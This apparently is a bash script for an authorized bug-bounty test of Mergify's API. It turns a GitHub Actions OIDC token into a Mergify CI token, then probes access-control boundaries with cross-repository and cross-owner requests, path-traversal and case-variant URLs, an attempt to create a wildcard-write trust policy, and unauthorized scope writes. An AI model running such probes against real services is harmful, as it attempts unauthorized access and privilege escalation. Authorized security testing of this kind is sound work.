#!/usr/bin/env bash
# Authorized security test (HackerOne: maru1001) against api.mergify.com.
# Mints this job's GitHub Actions ID token, exchanges it for a Mergify OIDC CI
# token, then checks the documented control: "The token reaches only the
# operations whose path names the job's repository."
# Prints status codes and short error codes only. No credential is ever echoed.
set -uo pipefail
API=https://api.mergify.com/v1

OIDC=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
  "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=https%3A%2F%2Fapi.mergify.com" | jq -r '.value // empty')
if [ -z "$OIDC" ]; then echo "FATAL: no ID token"; exit 1; fi
echo "ID token claims:"
echo "$OIDC" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq -c '{iss,aud,repository,repository_owner,sub,event_name}'

EX=$(curl -sS -o /tmp/ex.json -w '%{http_code}' -X POST "$API/ci/oidc/exchange" \
  -H 'Content-Type: application/json' --data-binary "$(jq -nc --arg t "$OIDC" '{id_token:$t}')")
echo "exchange: HTTP $EX  body=$(jq -c 'del(.token)' /tmp/ex.json 2>/dev/null || sed -E 's/"token":"[^"]*"/"token":"<redacted>"/' /tmp/ex.json | head -c 300)"
TOK=$(jq -r '.token // empty' /tmp/ex.json)
if [ -z "$TOK" ]; then echo "no CI token issued; stopping"; exit 0; fi
echo "CI token issued (value not printed)"

probe() { # verb url label
  code=$(curl -sS -o /tmp/b -w '%{http_code}' -X "$1" -H "Authorization: Bearer $TOK" "$2")
  printf '  %-6s %-78s -> %s  %s\n' "$1" "$3" "$code" "$(head -c 150 /tmp/b | tr -d '\n')"
}

echo "== A. own repository (control, must be allowed where permissions allow)"
probe GET "$API/ci/maru1009/repositories/test/test-states"        "/ci/maru1009/repositories/test/test-states"
probe GET "$API/ci/maru1009/repositories/test/tests/runs"         "/ci/maru1009/repositories/test/tests/runs"
probe GET "$API/ci/maru1009/repositories/test/quarantines"        "/ci/maru1009/repositories/test/quarantines"

echo "== B. a DIFFERENT repository of the SAME owner (must be refused)"
probe GET "$API/ci/maru1009/repositories/prompt-collection/test-states"  "/ci/maru1009/repositories/prompt-collection/test-states"
probe GET "$API/ci/maru1009/repositories/prompt-collection/tests/runs"   "/ci/maru1009/repositories/prompt-collection/tests/runs"

echo "== C. a DIFFERENT owner (must be refused)"
probe GET "$API/ci/davkharrr/repositories/test/test-states"       "/ci/davkharrr/repositories/test/test-states"
probe GET "$API/ci/mergifyio/repositories/mergify/test-states"    "/ci/mergifyio/repositories/mergify/test-states"

echo "== D. operations that name NO repository (documented: always refused)"
probe GET "$API/ci/maru1009/oidc/trust-policies"                  "/ci/maru1009/oidc/trust-policies"
probe GET "$API/orgs/maru1009/role-grants"                        "/orgs/maru1009/role-grants"
probe GET "$API/orgs/maru1009/logs"                               "/orgs/maru1009/logs"
probe GET "$API/application"                                      "/application"
probe GET "$API/user"                                             "/user"

echo "== E. path-normalisation attempts at the repository check"
probe GET "$API/ci/maru1009/repositories/test/../prompt-collection/test-states" "owner/test/../prompt-collection"
probe GET "$API/ci/maru1009/repositories/TEST/test-states"        "owner/TEST (case)"
probe GET "$API/ci/MARU1009/repositories/test/test-states"        "MARU1009/test (case)"

echo "== F. can this token widen itself? (documented: Owner only, and no-repo path)"
code=$(curl -sS -o /tmp/b -w '%{http_code}' -X POST "$API/ci/maru1009/oidc/trust-policies" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"provider":"github_actions","name":"oidc-widen-probe","permissions":{"*":"write"}}')
echo "  POST trust-policy {\"*\":\"write\"} -> $code  $(head -c 200 /tmp/b)"
if [ "$code" = "201" ]; then
  ID=$(jq -r '.id' /tmp/b)
  echo "  !!! CREATED $ID — cleaning up"
  curl -sS -o /dev/null -w '  cleanup DELETE -> %{http_code}\n' -X DELETE -H "Authorization: Bearer $TOK" "$API/ci/maru1009/oidc/trust-policies/$ID"
fi
echo "done"

echo "== G. ci_reporting-class write: the Owner dashboard session gets a bare 403 here"
SHA=$(git rev-parse HEAD 2>/dev/null || echo "")
echo "  head sha: ${SHA:-unknown}"
code=$(curl -sS -o /tmp/b -w '%{http_code}' -X PUT -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"scopes":["oidc-probe"],"all_scopes":false}' "$API/repos/maru1009/test/commits/$SHA/scopes")
echo "  PUT  /repos/maru1009/test/commits/<head>/scopes       -> $code  $(head -c 150 /tmp/b)"
code=$(curl -sS -o /tmp/b -w '%{http_code}' -X PUT -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"scopes":["oidc-probe"],"all_scopes":false}' "$API/repos/maru1009/prompt-collection/commits/$SHA/scopes")
echo "  PUT  sibling repo, same owner                          -> $code  $(head -c 150 /tmp/b)"
code=$(curl -sS -o /tmp/b -w '%{http_code}' -X PUT -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"scopes":["oidc-probe"],"all_scopes":false}' "$API/repos/davkharrr/test/commits/$SHA/scopes")
echo "  PUT  different owner                                   -> $code  $(head -c 150 /tmp/b)"
echo "done-G"
